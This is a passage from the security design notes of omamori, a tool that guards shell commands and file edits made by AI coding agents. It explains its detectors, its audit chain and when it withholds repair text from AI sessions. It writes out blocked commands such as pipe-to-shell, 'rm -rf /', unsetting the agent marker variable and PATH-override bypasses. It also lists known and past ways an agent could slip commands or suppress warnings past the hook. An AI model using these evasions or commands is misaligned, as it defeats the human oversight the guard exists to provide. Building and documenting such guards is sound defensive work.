- macOS resolves `/etc` to `/private/etc` — the blocked prefix list includes `/private` to cover this.

## Operator Warnings: Throttling and AI Disclosure

Two rules govern what omamori prints to stderr from code paths the PATH shim runs on
every guarded command.

**Throttling.** A warning that repeats once per command stops being information and
starts training the operator to skip it, so the audit-append warning (#359) and, since
[#473](https://github.com/yottayoshida/omamori/issues/473), the key-store warnings are
gated by an mtime sentinel under `~/.omamori` — at most one per 300 seconds, per warning
kind, per store. The sentinel is deliberately **not** in the audit data directory: every
warning it gates fires when something about that directory is unreadable, so a sentinel
beside them would be unwritable in the same failure and the warning would repeat anyway.
Throttling applies to the shim's constructor only; the strict-mode gate, the Layer 2 hook
path, and every interactive command stay loud. A blocked command is not repetition to be
damped down, and a command someone typed is not background noise.

**AI disclosure (SEC-R5).** In a session an AI agent is reading, omamori withholds
literal repair commands — the sentence that names a file and says what to do to it — and
substitutes "run it yourself, directly in your terminal". The condition itself is always
stated; suppressing the observation would hide a degraded store from its reader, which is
the opposite of the intent. A **prohibition** is not withheld: `#473` established that
"do not copy a `.retired` file over `audit-secret`" must reach the reader most likely to
perform the action it forbids, since that action destroys the key the store's newer
entries were signed with.

**Paths in a warning** ([#509](https://github.com/yottayoshida/omamori/issues/509)). A
keyring warning names the file it could not read, and four human surfaces print it.
`omamori audit verify`, `omamori report` and `omamori audit hash-cwd` print it in full, in every
session: they are the commands a person runs to look at the audit store itself — `hash-cwd` is
an investigator's tool — and `audit verify` is the one the
SEC-R5 substitution above sends a person to ("run `omamori audit verify` directly in your
terminal") — the file's name is what they need there. `omamori doctor` is the health summary
of the whole installation, and in a session an AI agent is reading it counts keyring problems
instead of listing them. Machine-readable output does not carry the warnings at all: neither
`report --json` nor `doctor --json` includes them. The split is deliberate — by what the
command is for, not by which surface happened to be edited.

**Residual risks in these two mechanisms**, all found by review while closing `#473` and
all recorded rather than fixed:

- ~~**Four more printers on the same path are still unconditional**~~
  ([#518](https://github.com/yottayoshida/omamori/issues/518)) — **closed.** All four now go
  through the throttle, each with its own sentinel kind. The **AI gate was deliberately not
  extended to them**: read against the code, none of the four carries a repair — they state a
  condition and a consequence — so there was nothing for it to withhold, and adding it would
  have pressed toward removing the condition itself, which the rule above forbids.
- ~~**The disclosure gate consults the built-in detector list, not the operator's**~~
  ([#527](https://github.com/yottayoshida/omamori/issues/527)) — **closed for the key-store
  repair.** The verdict now travels from the caller that loaded the configuration, the way
  `KeyWarnPolicy` already carried the throttle decision (ADR-0009). Counting **print sites**
  rather than producers turned three into six: `audit verify` reaches the sentence through
  `Ok(result).key_store_failure.remedy` as well as through `Err(KeyringUnusable)`, and the
  shim's strict-mode block carried a repair of its own — one of whose two suggestions was to
  switch off the enforcement that had just blocked the command. The shim's substitutes now name
  `omamori audit verify`, which is where the sentence is actually printed; they used to name
  `doctor`, which does not print it and forwards to `audit verify`, so following the route
  reached the withheld text in two hops. `audit verify` and `key rotate` print it themselves, so
  when they withhold they point at rerunning **that** command in a terminal — naming a different
  command is what built the two-hop route.

  **Not closed by the same change**, and each recorded rather than assumed away:

  - ~~**Other SEC-R5 sites still ask the built-in list**~~
    ([#519](https://github.com/yottayoshida/omamori/issues/519)) — **closed for `doctor`.** Its
    verdict now comes from the configuration the invocation loaded, and `--fix`'s three failure
    messages are gated as well: that path is reachable in a declared-detector session precisely
    because `guard_ai_config_modification` reads the built-in list, so such a session is refused
    disclosure and permitted enforcement. The verdict **fails closed** on a config that cannot
    be read, is `degraded` (the merge has already fallen back to the built-in list), or has no
    resolvable path at all — `HOME` unusable with no absolute `XDG_CONFIG_HOME` produces
    `Ok(degraded: false)` from `load_config`, which would otherwise read as "no detectors
    declared".

    **The earlier wording here named `explain`, which was wrong.** `cli/explain.rs` makes no
    SEC-R5 decision — it holds no `is_ai_environment()` call and no detector evaluation; its
    "run this command directly in your terminal (not via AI)" is a fixed line on the blocked
    branch. Nothing about it changed; the list did.

    **`setup` remains**, and structurally rather than pending: `cli/setup.rs` decides before the
    point documented as failing ahead of any file I/O, so `load_config` cannot go there.
  - **Enforcement keeps its own answer.** `guard_ai_config_modification` reads the built-in
    list on purpose — an agent that can narrow the operator's list must not thereby unlock the
    guard against narrowing it. The consequence is visible: a session that added a detector has
    its repairs withheld while still being able to run `omamori audit key rotate`, because the
    guard does not see the added detector.
  - **The gate is on omamori's own output, not on the values.** `KeyStoreFailure.remedy` and
    `AuditError::KeyringUnusable` are `pub`, so a Rust caller embedding omamori still receives
    the text. SEC-R5 is a rule about what this CLI prints.
  - **`config.toml` is now a disclosure-control surface.** It is covered by
    `PROTECTED_FILE_PATTERNS` and by the guard above, but neither stops a direct write by the
    same OS user — the trust level this document already records. The decision rests on the
    operator's declaration being authoritative, not on the file being tamper-proof.

  **Deliberately outside SEC-R5**, both found by re-scanning the print sites after the fix and
  recorded so the next reading of this rule does not have to re-derive them: `audit verify`'s
  "look for `<file>`, in the directory holding `audit.jsonl`, and re-run" names a file but asks
  the reader to *look*, not to change or delete anything; and `audit key rotate`'s "set
  `audit.path` explicitly in `config.toml`, or fix `HOME`" describes an environment that cannot
  resolve a path at all, not a degraded key store, and setting a path weakens no protection.
- **The unknown-tool sentinels can be planted from a shell command** ([#577](https://github.com/yottayoshida/omamori/issues/577)). A sentinel under
  `~/.omamori` marks a tool name as already recorded today ([ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)); `touch`ing one for a name
  ahead of time leaves that tool's first call of the day unrecorded. A `touch` or any other
  write the hook recognises is refused since [ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md); a write it does not
  recognise ([What a Shell Write Is](#what-a-shell-write-is-577)) still plants one. The editor tools cannot, for the
  reason below. The record is marked only once it has been written, so a failed
  append is retried rather than lost.
- **A throttle sentinel can be refreshed from a shell command**
  ([#520](https://github.com/yottayoshida/omamori/issues/520), [#577](https://github.com/yottayoshida/omamori/issues/577)). `~/.omamori` is protected as a whole since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md), so an editor tool can no longer
  create or refresh the sentinel, nor can a `touch` since [ADR-0021](docs/adr/0021-a-shell-command-is-judged-by-where-it-writes.md); a shell write the hook
  does not recognise ([What a Shell Write Is](#what-a-shell-write-is-577)) still can — its name is a
  truncated digest of the secret path, which follows from the config — and so keep the
  warning suppressed. This hides a notification, not the evidence: entries are still stamped
  `UNRESOLVED_KEY_ID`, and `verify`, `status` and `doctor` still report the state from the
  store itself.
- ~~**Two key-store reasons share one sentinel**~~
  ([#521](https://github.com/yottayoshida/omamori/issues/521)) — **closed.** Each reason has
  its own sentinel kind, and the one reason whose text changes with the disclosure gate — an
  unreadable epoch record, with or without its repair — has one per text, so an AI session's
  copy cannot hold back the copy with the repair either.

## Environment Variable Detection

Detection uses **exact value matching**:
- `CLAUDECODE=1` is detected; `CLAUDECODE=true` or `CLAUDECODE=yes` is **not**
- `CLINE_ACTIVE=true` is detected; `CLINE_ACTIVE=1` is **not**

This is intentional: each detector's expected value is sourced from the actual tool implementation. If a tool changes its env var value in a future release, the detector must be updated.

## Hook Coverage (Layer 2)

### Recursive Unwrap Stack (v0.6.0+)

Layer 2 hooks use a **token-aware Recursive Unwrap Stack** implemented in Rust (`src/unwrap.rs`). The hook pipeline runs in two phases:

1. **Phase 1B — Token-level detectors**: `detect_env_var_tampering` (blocks `unset CLAUDECODE`, `export -n`, `env -u` on protected env vars, and an assignment to one, whatever the value: ahead of a command, after `export`, `declare`, `typeset` or `readonly`, or given to `env`) and `detect_path_shim_bypass` (blocks `PATH=/usr/bin:$PATH rm`, `env PATH=...` and macOS's `env -P` targeting shimmed commands, behind another wrapper too; not behind `sudo`, `doas` or `pkexec`, which unless told to do not pass on the variables the shim knows an AI by). These run after `shell_words::split` for position-aware detection.

2. **Phase 2 — Unwrap Stack** (token-level): Tokenizes the command, strips shell wrappers, extracts inner commands from shell launchers, and evaluates each extracted command against the configured rules. Eight builtin `omamori-*-block` rules protect against self-modification commands.

**v0.10.4 meta-pattern removal**: Prior to v0.10.4, a Phase 1A substring-matching layer (`META_PATTERNS_PATH` with 18 entries and `META_PATTERNS_VERB` with 7 entries) ran before Phase 1B. This layer was removed in v0.10.4 because it caused 5-12 false-positive blocks per day on legitimate developer workflows (`grep` on config paths, commit messages mentioning protected files, etc.) and was bypassable via script file indirection. All protection previously provided by meta-patterns is now covered by Phase 1B token-level detectors (env var tampering, PATH override bypass), Phase 2 builtin rules (`omamori-*-block` for self-modification verbs), and `PROTECTED_FILE_PATTERNS` (Edit/Write tool gate). The `detection_layer` value `"layer2:meta-pattern"` is retained in the taxonomy for Phase 1B BlockMeta verdicts.

| Capability | Detection |
|-----------|-----------|
| Shell wrappers (`sudo`, `env`, `nohup`, `timeout`, `nice`, `exec`, `command`, `doas`, `pkexec`, `time`) | Stripped recursively to expose inner command, together with their options and the values those take: in the option's own word or the next one, behind bundled letters, a long name cut short, up to a `--`. `env` is read both as GNU's and as macOS's would read it, since they differ (`env --unset X …`) and the text does not say which one runs, nor whether `env` and `/usr/bin/env` are the same one (two given by different paths are read alike). An option is **Blocked** when the shell decides which letter it is or how many words it makes (`sudo -${X} …`); in a value (`sudo -u "${USER}"`) an expansion stands and counts as one word, which is not so in bash when it has no quotes and holds a blank. Not read yet ([#593](https://github.com/yottayoshida/omamori/issues/593)): what `env -S` is given, past a word of its own, and an unquoted `$( … )`, `` `…` ``, `${ … }` or array subscript with a blank written in it |
| Reserved words at a command's head (`!`, `{`, `if`, `then`, `elif`, `else`, `while`, `until`, `do`) | Skipped, so the command after them is the one checked |
| Subshells (`( … )`, `((cmd); …)`, `then(…)`) | Opened, so the commands inside are checked; the parentheses of `$( … )`, `<( … )`, `x=( … )`, `f()`, `[[ … ]]` and `(( … ))` arithmetic are left in their words |
| Shell launchers (`bash -c`, `sh -c`, `zsh -c`, `dash -c`, `ksh -c`) | Inner command extracted and recursively parsed |
| Full-path shells (`/usr/local/bin/bash -c`) | Recognized via basename matching |
| Combined flags (`bash -lc`) | Detected via flag suffix matching |
| Compound commands (`cmd1 && cmd2`) | Split and each segment checked independently |
| Pipe-to-shell (`curl url \| bash`) | **Blocked** unconditionally |
| Process substitution (`bash <(...)`) | **Blocked** |
| Dynamic generation (`bash -c "$(cmd)"`) | **Blocked** (fail-close) |
| `env KEY=VAL cmd` | KEY=VAL pairs skipped; actual command evaluated |
| PATH override bypass (`PATH=/usr/bin:$PATH rm`, `env PATH=/usr/bin rm`) | **Blocked** (v0.10.1). Inline assignment and `env` grammar variants (macOS's `-P` included) detected via `detect_path_shim_bypass()` using `SHIM_COMMANDS` as single source of truth. See [#227](https://github.com/yottayoshida/omamori/issues/227). |

**Structural findings and the rules** ([#585](https://github.com/yottayoshida/omamori/issues/585), [#586](https://github.com/yottayoshida/omamori/issues/586), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md)). A pipe into a shell, or text the word splitter cannot split, is a structural finding that `[structural] action = "materialize"` (the default) allows with a staging receipt. Through `1.4.0` the hook stopped reading at the first such finding, so no rule was matched against any part of the command: `git push --force; curl … | bash`, a guarded command after twenty-one `true;` segments, and `omamori override disable …` behind either were allowed. Every part of the command is now read and matched first — text the splitter cannot split is split by a scan that never fails: it keeps quoted text in one word and takes the quote marks off, an operator outside quotes still separates commands, inside parentheses too, and each line of a heredoc body outside a substitution is read on its own, so a quote in it cannot carry past the body's end — and the structural finding decides only a command no rule blocks. A finding that blocks on its own — a command substitution inside `bash -c` — now blocks wherever it stands; through `1.4.0` one behind a pipe into a shell or an unsplittable line was materialized. A break-glass bypass lifts the one rule it names: the rest of the command is still matched, and a structural finding in it still follows `[structural] action`. The limits on segments and words are raised to 2,000 and 20,000, counted over the whole command — the commands inside `bash -c` and its like included — and a command past them is blocked rather than materialized: the part past the limit would go unchecked. Each line of a heredoc body the hook reads as commands counts as a segment, so `python3 run.py <<'EOF'` with more than 2,000 lines is blocked; a body set aside as text (above) is not counted. Under `[structural] action = "block"` the raised limits move the other way: a command of 21 to 2,000 segments, or 1,001 to 20,000 words, that no rule blocks is allowed, where `1.4.0` blocked it unread.

**Redirections** ([#586](https://github.com/yottayoshida/omamori/issues/586), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md)). The shell applies a redirection the same wherever it is written in a simple command; a rule reads a command's words by position. Through `1.4.0` a redirection written between a program and its arguments moved the words a rule looks for: `omamori 2>/dev/null override disable …`, `omamori>/dev/null …`, `omamori <&- …`, `env 2>/dev/null -i omamori …`, `unset 2>/dev/null CLAUDECODE`, `2>/dev/null unset CLAUDECODE` and `10>/dev/null omamori …` were allowed while the same commands without it were blocked. The hook now also reads each command with its redirections moved to its end, at every depth of `bash -c` — as zsh reads the operators, and where a `!` is in the command as bash does too — and blocks if any reading is blocked. Only what the shell reads as a redirection moves — an operator outside quotes, substitutions, `[[ ]]` and parentheses, with its descriptor (`2>`, `10>`, `{fd}>`) and its word, a process substitution in that word included, and not `<(` or `>(` — so `omamori doctor --base-dir '>' --fix` and `echo \>| omamori …` are read as written. zsh's clobbering and both-stream operators (`>!`, `>>|`, `&>!`, `>&|` …) are read as zsh reads them, and `>!` also as bash reads it (`>` with the target `!`). An unescaped `>` followed by `|`, or `<` or `>` followed by `&`, is read as one redirection, not as a pipe or a background `&`. A redirection inside `( … )` is not moved: the rules do not read the commands inside parentheses.

**Comments** ([#585](https://github.com/yottayoshida/omamori/issues/585), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md)). Through `1.4.0` a `#` at the start of a word hid everything after it in the command, not only the rest of its line: the hook turned newlines into separators before the word splitter, which ends a comment only at a newline. A guarded command on any line after a comment line — `# update the remote` and then `git push --force` — was allowed, Phase 1B's checks included. Newlines are now kept, so a comment ends at its line, and a quote inside a comment no longer shifts the reading of the lines after it. Where the shell reads a `#` as part of a word but the splitter would take it for a comment — inside backquotes, a substitution, arithmetic, a parameter or `[[ … ]]` expression, or quotes nested in a substitution — the `#` is escaped for the splitter, so it hides nothing either. That escaping only ever adds a character: where the hook cannot follow the shell's reading of a command — a heredoc delimiter that is not a plain word, a `)` that closes nothing — it escapes nothing from there on, and a `#` there can still hide the rest of its own line, as through `1.4.0`; it no longer hides the lines after it. An ANSI-C quoted string outside other quotes is split as the double-quoted string of the same words.

**Heredoc bodies** ([#585](https://github.com/yottayoshida/omamori/issues/585), [ADR-0020](docs/adr/0020-the-hook-splits-a-command-as-the-shell-does-only-where-it-is-sure.md)). The hook reads a command line by line, and through `1.4.0` it read a heredoc's body as lines of commands too, so writing a file with `cat > notes.md <<'EOF'` whose text held `git push --force` on a line of its own was blocked. A body is now set aside — neither the rules nor Phase 1B see it — only where the hook is certain it is input to a program that takes it as data. All of these must hold:

- **The body.** The `<<` stands outside every quote, substitution, expansion, group and comment; the delimiter is a plain identifier, quoted whole or not; a line holding only the delimiter closes the body, and an unquoted delimiter's body continues no line with `\`. A word that begins with `[[` stands nowhere in the command but at the head of a command outside every substitution, and between it and its `]]` there is no `#` outside quotes and expansions but `$#`.
- **The reader.** It is `cat`, `tee`, `jq`, `grep` or `wc`; `yq` with neither the option that lets its expressions run programs nor a `{` in its arguments; an interpreter (`python`, `python3`, `node`, `ruby`, `perl`) that takes the body as its program, unless that is a `perl` program with a `#!` in it or under an unquoted delimiter; `git commit`, `tag`, `notes` or `hash-object`, that word right after `git`, given its input by `-F`, `--file` or `--stdin` and no other option but a fixed list of flags that take no value (`-a`, `-q`, `--amend`, `--no-verify` and the like); `gh pr`, `issue` or `release` told to read it by `-F`, `--body-file` or `--notes-file` with `-`; or `gh api` or `gh gist create`.
- **The reader's name.** Nothing stands before it but redirects, assignments and wrappers without an option (`sudo tee`, not `sudo -u x tee`). Every word up to it, redirects aside, is written in letters, digits, `~_./:=@%+,-` and double quotes, which may hold spaces; a `$x` or `${x}` stands only inside the double quotes (`"$VENV/bin/python3"`) or in an assignment that comes first.
- **Where its input and output go.** The `<<` has no descriptor written before it (`3<<`). Its command feeds no pipe and names no device or descriptor path (`/dev/…`, `/proc/…`), no descriptor above 2, no named descriptor, no duplication to anything but 1, 2 or `-`, and no redirect after the `<<` together with a word a shell might run something to expand: one that holds a parenthesis, a backquote, or an expansion other than a plain variable (`$x` with no `[` after it, `$$`, `${x}`, `${x%…}`, `${x#…}`, `${x/…}`, `${x:-…}`), quoted or not. Nor does the body of a later heredoc on the same command hold anything of the kind, unless its delimiter is quoted.
- **The rest of the command.** It defines no function or alias, has no word `hash` and no process substitution anywhere, and holds no group, loop or other compound command, `for((…))` and zsh's `repeat`, `foreach` and `{cat …}` included. The hook reads a command twice, once following nested quotes and once not, and wherever the first finds the end of a command the second is outside every quote. An operator that is quoted or escaped ends none.

An interpreter takes the body as its program when it has no arguments or only `-`; and, where the delimiter is quoted, when `-` comes after nothing but flags on this list, whatever follows the `-`: for `python` and `python3`, `-I`, `-B`, `-E`, `-s`, `-S`, `-u`, `-O`, `-OO`, `-q`, `-P` and `-b`, each written on its own; for `node`, `--input-type=module` and `--input-type=commonjs`.

Every other body is read as commands, as before: a shell's (`bash <<EOF`, `sudo -s`, `su`), one handed on to another program, one whose reader can run its input (`awk`, `sed`, `sort`, `sqlite3`, `psql`, `mysql`), and every body of a command in which any `<<` is not certain. Through `1.5.0` an interpreter with a flag or an argument beside its `-`, or a redirect written apart from its target, had its program read as commands, and a body was set aside in some commands where a shell could run it: where the reader's name was a word of a substitution, of an expansion or of another command's arguments, or stood behind a variable or braces that expand to other words; where a quoted `>` among an interpreter's arguments was taken for a redirect; beside a redirect, an assignment or a second heredoc that runs a command, or a copy of the input on another descriptor; where `hash` or a function written `name( )` had changed what the name runs; in a loop written `for((…))` or in zsh's own forms; after a comment inside `[[ … ]]`; and where an option, or the `#!` of a `perl` program, makes the reader start another program on its input.

The hook does not look into:

- what an interpreter does with the program it is given, as for `python -c`;
- what stands in for the reader when the command runs: another program put at that path or in `PATH`, or a function or alias defined by `eval`, by a sourced file or through the shell's own tables;
- what the environment, `git`'s configuration and hooks, or a word the command holds only once it runs — the value of a variable, the output of a substitution, a file name a pattern matches — makes the reader start;
- a `$(…)` or backquotes in the body of an unquoted delimiter, which the shell runs before the reader starts, any more than in an argument ([#593](https://github.com/yottayoshida/omamori/issues/593));
- a script the command writes and then runs (`cat > x.sh <<'EOF' … EOF; bash x.sh`), however it was written — `printf … > x.sh; bash x.sh` was never checked either.

### Supported Shell List

`bash`, `sh`, `zsh`, `dash`, `ksh`. Detected by basename (full paths recognized). `fish` and `nushell` are not currently supported — they may be added based on real-world bypass reports (corpus-driven).

### Claude Code Hooks

The generated PreToolUse hook script is a thin wrapper that delegates to the omamori binary via its absolute path (resolved via `resolve_stable_exe_path()` at install and hook regeneration time):

```sh
cat | /usr/local/bin/omamori hook-check --provider claude-code
exit $?
```

**Which tools reach it** ([ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)). The `settings.json` entry `omamori install --hooks` writes has `"matcher": "*"`: every tool call goes through `hook-check`, which routes it by the shape of its input ([Scope: unknown / new tools](#scope-unknown--new-tools-v096)). From v0.9.7 through 1.3.0 the entry said `"Bash"` and nothing but shell commands reached the hook, so the file-protection guard and the shape routing were implemented, tested by calling `hook-check` directly, and never ran in a Claude Code session ([#576](https://github.com/yottayoshida/omamori/issues/576)). An entry still saying `"Bash"` is rewritten on the first guarded command after the upgrade, and `omamori doctor` fails it until then. A Claude Code session that is already running keeps the hooks it started with until it is restarted.

**Only a shell command is approved.** On an allow, `hook-check` prints `permissionDecision: "allow"` for a call named `Bash` and for nothing else (#62 added it so that Auto mode would not prompt for every command omamori had already judged). Claude Code reads that value as approval and skips its own prompt, so every other allowed call exits 0 with nothing on stdout — Claude Code's "no decision" — and the user's permission settings decide. A tool that merely carries a `command` field (`Monitor`, some MCP tools) is checked like a shell command and is still not approved.

**When omamori cannot answer** — its binary missing, the hook script broken — the wrapper exits 2, and that stops every tool call in Claude Code, not only shell commands. This is the fail-closed half of G-6. A `!` command in Claude Code does not pass through the hook and can run `omamori install --hooks`.

### Cursor Hooks

The `omamori cursor-hook` subcommand uses the same `check_command_for_hook()` pipeline internally, with Cursor's JSON stdin/stdout protocol.

### Fail-Close Guarantees

| Failure mode | Behavior |
|-------------|----------|
| Parse error (unclosed quote, etc.) | The rules see the text split by a scan that never fails; with no rule match, `[structural] action` decides (default: allow with a staging receipt) |
| Recursion depth > 5 | BLOCK |
| Word count > 20,000 across the whole command | BLOCK |
| Segment count > 2,000 across the whole command | BLOCK |
| Input size > 1 MB | BLOCK |
| `$(...)` or backtick in shell launcher inner | BLOCK |
| OOM / panic | Process exit (hook failure = AI tool blocks) |

### Layer 2 Deny Coverage (v0.9.7+)

Pre-v0.9.7, Layer 2 hook deny verdicts (`BlockMeta` / `BlockRule` / `BlockStructural`) wrote to stderr but did not append to the HMAC audit chain. The marketed moat — tamper-evident audit chain that survives the AI agent itself — therefore covered Layer 1 (PATH shim) cleanly but had a structural gap at Layer 2. v0.9.7 closes that gap: every Layer 2 deny verdict appends an audit event with `action = "block"`, `result = "block"`, and `detection_layer` from the v0.9.7 taxonomy.

| Verdict | `detection_layer` value |
|---------|------------------------|
| `BlockMeta` (Phase 1B token-level: env-var tampering, PATH override bypass) | `"layer2:meta-pattern"` |
| `BlockRule` (token-level rule match) | `"layer2:rule"` (with `rule_id` carrying the matched rule name) |
| `BlockStructural` with transparent wrapper | `"layer2:pipe-to-shell:{wrapper}"` (e.g. `"layer2:pipe-to-shell:env"`, `"layer2:pipe-to-shell:sudo"`; wrapper basename comes from `unwrap::TRANSPARENT_WRAPPERS`) |
| `BlockStructural` without wrapper (parse error / depth / dynamic generation / process substitution / bare-shell pipe RHS) | `"layer2:structural"` |

#### Channel separation (v0.9.5 invariant maintained)

Wrapper kind flows into the audit log only. Block-reason **stderr** text remains the v0.9.5 fixed string (`"pipe to shell interpreter"` for all pipe-to-shell variants regardless of wrapper). The two channels are deliberately separated: an AI agent observing only stderr cannot iterate on wrapper variants (`env bash` blocked → try `sudo bash` → blocked → try `nice bash` → ...) because the block message is identical, while a forensic operator reading the audit log gets full attribution including the specific wrapper basename.

**Two carriers, both hashed on v2 entries (#177 B2/B3)**: the audit log records the wrapper basename twice — as the `:{wrapper}` suffix of `detection_layer` and as the standalone `AuditEvent.wrapper_kind` field. As of `CHAIN_VERSION` 2 (#177 B3), both carriers are part of `HashableEventV2` and are chain-protected on any entry that declares `chain_version: 2`. On a `chain_version: 1` entry, `wrapper_kind` is **not** hashed (`HashableEvent`, the v1 preimage, does not include it) — a same-user attacker can alter `wrapper_kind` on a v1 entry without breaking the hash chain, though `detection_layer`'s copy of the same fact remains chain-protected there too, since `detection_layer` has been part of the hashed struct since v1. This v1/v2 split is permanent: existing v1 audit.jsonl bytes are never rewritten (see ADR-0007), so v1 entries never retroactively gain `wrapper_kind` protection. The suffix therefore stays, on new entries too, with no sunset scheduled ([ADR-0022](docs/adr/0022-detection-layer-keeps-its-wrapper-suffix.md), closing #459): a reader of a log started before 0.16.0, when `CHAIN_VERSION` became 2, has to keep reading it for the v1 entries, so dropping it from new entries would remove nothing on the reading side and give consumers filtering on the documented values a second shape.

#### Forensic semantics (v0.9.8+)

An audit row exists for every **Claude Code / Codex `hook-check` Layer 2 deny verdict** (`BlockMeta` / `BlockRule` / `BlockStructural`; a file-protection block, `layer2:file-protection`, including a refusal because the working directory could not be resolved, `rule_id: unresolvable-base`; and a refusal of input that could not be validated, `layer2:input-validation`, which records the tool name but not the input — the last two recorded since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md), the release that made Claude Code send every tool to the hook); the **absence** of a row in those provider paths implies `Allow` (or, in the limit, a missed-detection bypass). Provider scope is deliberate: Cursor hooks emit stderr-only deny messages without an audit-log append (see `### Cursor Hooks` above for the integration boundary), so absence in the audit log does NOT imply Cursor deny did not happen. HMAC chain integrity is not the same as forensic completeness — the chain protects against tampering with recorded events, not against under-recording. When investigating an incident or verifying coverage on the in-scope providers, treat audit-log absence and audit-log presence as orthogonal signals: HMAC `omamori audit verify` proves the recorded events are unforged, while `omamori hook-check --provider claude-code` dry-run on the same `tool_input.command` proves whether the structural pipeline reaches a deny at all. The two together close the gap; either alone is insufficient.

#### Audit-append failure semantics (SEC-7)

Layer 2 deny audit append is **best-effort with respect to the hook decision** but **not silent with respect to observability**: an append failure (config load error, audit secret missing, disk full, permissions) does not flip the block decision (the user's command stays blocked at exit code 2), but a stderr warning surfaces so the user knows the audit chain has a gap for that event. This mirrors the `audit_log_unknown_tool_fail_open` (PR6) pattern: fail-close on the safety-critical decision, fail-open on observability.

#### Schema migration note (parser developers)

This v0.9.7 change did not require a `CHAIN_VERSION` bump on its own (that came later, from #177 — see [Forward-Unknown Chain Versions](#forward-unknown-chain-versions-177)). The new `detection_layer` values follow the precedent set by v0.9.6's `"shape-routing"` value (PR6): they are added to the existing string field with no schema break, and parsers that do not recognise the new values must treat them as opaque. SIEM pipelines that filter on `detection_layer == "layer1"` only will silently exclude the new Layer 2 deny events; pipelines that want full Layer 2 coverage should match `detection_layer` values starting with `"layer2:"`.

`is_valid_detection_layer` (in `src/engine/hook.rs`) validates against a fixed taxonomy — static prefixes (`"layer1"`, `"shape-routing"`, `"layer2:meta-pattern"`, `"layer2:rule"`, `"layer2:structural"`) plus the `"layer2:pipe-to-shell:"` prefix paired with a wrapper basename from `unwrap::TRANSPARENT_WRAPPERS`. The `"layer2:meta-pattern"` value is retained for Phase 1B BlockMeta verdicts (env-var tampering, PATH override bypass). Adding a new transparent wrapper to that constant automatically becomes a valid detection_layer extension; adding a new top-level layer category requires an explicit constant update.

#### What is *not* covered

- **Cursor hooks** (`run_cursor_hook` in `src/engine/hook.rs`) still emit deny verdicts to stderr only. Audit-chain integration for the Cursor path will follow in a separate PR; the protection guarantee for Cursor is unchanged but observability remains stderr-only for that provider in v0.9.7.
- **Layer 2 allow events** (every `omamori hook-check` that returns 0) are not appended. The chain captures deny narrative end-to-end, not full traffic.

### Scope: unknown / new tools (v0.9.6+)

AI tool platforms ship new tools and rename existing ones on their own cadence; omamori is locally installed and updated on the user's cadence. A `tool_name` allowlist baked into the binary would always be slightly behind reality, so we route by **payload shape** instead of by name. See [docs/how-it-works.md](docs/how-it-works.md) → "How omamori handles new / renamed tools".

**In Claude Code this needs every tool to reach the hook**, which it does since [ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md) and did not from v0.9.7 through 1.3.0 ([#576](https://github.com/yottayoshida/omamori/issues/576) — see [Claude Code Hooks](#claude-code-hooks)). **Names relax, they never tighten**: once a call is routed as a file operation, `Read`, `Grep` and `NotebookRead` are checked for the audit secret alone (a file named `audit-secret*`, or a directory holding one); `Glob` and `LS`, which list names and read nothing, are not checked; every other name, including one omamori does not know, gets the whole protected list — so a writing tool that is renamed is still treated as a writer.

The threat we care about: a provider-side rename of a write/exec tool silently bypasses Layer 2. Pre-v0.9.6, `HookInput::UnknownTool` short-circuited to allow regardless of the carried `tool_input`. Codex adversarial-review ② A-2 (2026-04-23, critical) flagged this as a forward-compat fail-open, and v0.9.6 closes it: a payload like `{"tool_name":"FuturePlanWriter","tool_input":{"command":"/bin/rm -rf /"}}` now reaches the full shell pipeline (Phase 1B detectors, Phase 2 rules, unwrap stack) on the strength of the `command` field alone. Wrong-type routing fields fail closed: for a call named `Bash`, any of them; for any other tool, a `command` or `cmd` that is not a string — an exec shape omamori cannot inspect — while a `path` or `url` of another type is ignored and the call is routed by what remains. An empty `tool_input` is refused only for `Bash`; many tools take no arguments.

The residual risk is `tool_input` shapes we don't recognise at all (no `command`/`cmd`/`file_path`/`path`/`notebook_path`/`url`). That's still **Allow**, on purpose: starting to block unreviewed payload shapes would break user workflow on every legitimate AI tool update. But the silence is gone — the call is recorded as an `unknown_tool_fail_open` event in the audit chain, stderr carries a one-line hint, and `omamori doctor` surfaces a 30-day count. **Once per tool name per day** ([ADR-0018](docs/adr/0018-every-claude-code-tool-reaches-the-hook.md)): with every Claude Code tool routed to the hook, `AskUserQuestion`, `Agent` and most MCP calls land here, and a record costs a locked append and two syncs (35–41 ms measured, against 7–9 ms for the rest of the hook). A sentinel under `~/.omamori` keyed by the tool name gates it, so a new or renamed tool is still recorded the first time it appears.

A path carried in a field other than those three — an array of `paths`, an Artifact upload's `file_paths` or `files` (routed as a URL, since it also carries `url`) — and a `Grep` given no `path` (it searches the working directory) are not checked against the protected list. Neither is a `Grep` started above the directory that holds the secret. Users review the events with `omamori audit unknown`.

The 30-day count assumes a roughly correct, monotonic OS clock. The cutoff is computed as `now_utc() - 30 days` and applied as a `>=` filter on the per-event RFC 3339 timestamp, so significant NTP rewinds or other clock anomalies move the cutoff window and silently shrink or zero the count. Treat the surfaced number as a drift indicator, not a forensic counter — investigate an unfamiliar tool name via `omamori audit unknown` and HMAC-verify suspicious windows with `omamori audit verify` rather than relying on the doctor count alone.

This is a **trade-off, not a complete mitigation**. Threat-model implications:

- An adversary aware of this scope could intentionally craft a `tool_input` shape that matches none of our known fields — say `{"prompt":"...","payload":"..."}` — to land in the observable fail-open branch. The damage they can do that way is limited (whatever the AI tool itself ends up doing with that payload is outside omamori's enforcement layer), and the call leaves a trail in `audit unknown`.
- Stricter posture (block-by-default-on-unrecognised-shape) is tracked as opt-in `strict-mode` for a follow-up release, for users who would rather break workflow than allow an unobserved tool.
- Audit log integrity: events use the existing `action` field with a new value (`"unknown_tool_fail_open"`) and the existing `detection_layer` field with a new value (`"shape-routing"`); no `CHAIN_VERSION` bump, no schema break, parsers that don't recognise the values treat them as opaque.

#### Known limitations carried into v0.9.6

